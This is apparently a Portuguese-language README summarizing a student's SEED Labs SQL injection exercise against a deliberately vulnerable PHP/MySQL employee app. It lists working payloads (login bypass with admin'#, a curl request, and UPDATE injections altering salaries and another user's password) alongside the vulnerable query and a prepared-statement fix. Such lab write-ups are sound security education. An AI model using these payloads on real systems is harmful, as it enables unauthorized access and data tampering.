# 01 · SQL Injection

**Relatório completo:** [relatorio.pdf](relatorio.pdf) · **Enunciado:** [SEED Labs – SQL Injection](https://seedsecuritylabs.org/Labs_20.04/Web/Web_SQL_Injection/)

A aplicação-alvo é um sistema de perfis de funcionários (Apache/PHP + MySQL) que monta as queries concatenando direto a entrada do usuário:

```php
$sql = "SELECT ... FROM credential WHERE name= '$input_uname' and Password='$hashed_pwd'";
```

## Ataques

| Task | Ataque | Payload | Resultado |
|------|--------|---------|-----------|
| 2.1 | Bypass de login pelo navegador | `admin'#` | Login como admin sem senha; dados de todos os funcionários expostos |
| 2.2 | Mesmo ataque via linha de comando | `curl '...unsafe_home.php?username=admin%27%23&Password='` | HTML com todos os registros |
| 2.3 | Dois statements separados por `;` | — | Bloqueado: `mysqli::query()` não executa mais de um statement |
| 3.1 | Aumentar o próprio salário (campo *NickName*) | `', salary=999999 WHERE name='Alice'#` | Salário alterado |
| 3.2 | Alterar o salário de outro funcionário | `', salary=1 WHERE name='Boby'#` | Salário do Boby reduzido para 1 |
| 3.3 | Trocar a senha de outro usuário | `', Password='<sha1 de hacked123>' WHERE name='Boby'#` | Login como Boby com a nova senha |

## Contramedida

Reescrevi o endpoint vulnerável com **prepared statements**, separando o código SQL dos dados: [codigo/unsafe.php](codigo/unsafe.php).

```php
$stmt = $conn->prepare("SELECT ... FROM credential WHERE name = ? AND Password = ?");
$stmt->bind_param("ss", $input_uname, $hashed_pwd);
$stmt->execute();
```

Depois da correção, `admin'#` é tratado como texto literal e o login falha, enquanto o login legítimo continua funcionando.

## Aprendizados

- Poucos caracteres bastam para contornar autenticação e comprometer integridade (salários) e credenciais (senhas).
- Prepared statements resolvem a causa raiz. Sanitização manual não resolve.
- No macOS a rede interna do Docker não é roteável a partir do host, então foi preciso mapear o hostname para `127.0.0.1` com redirecionamento de porta.
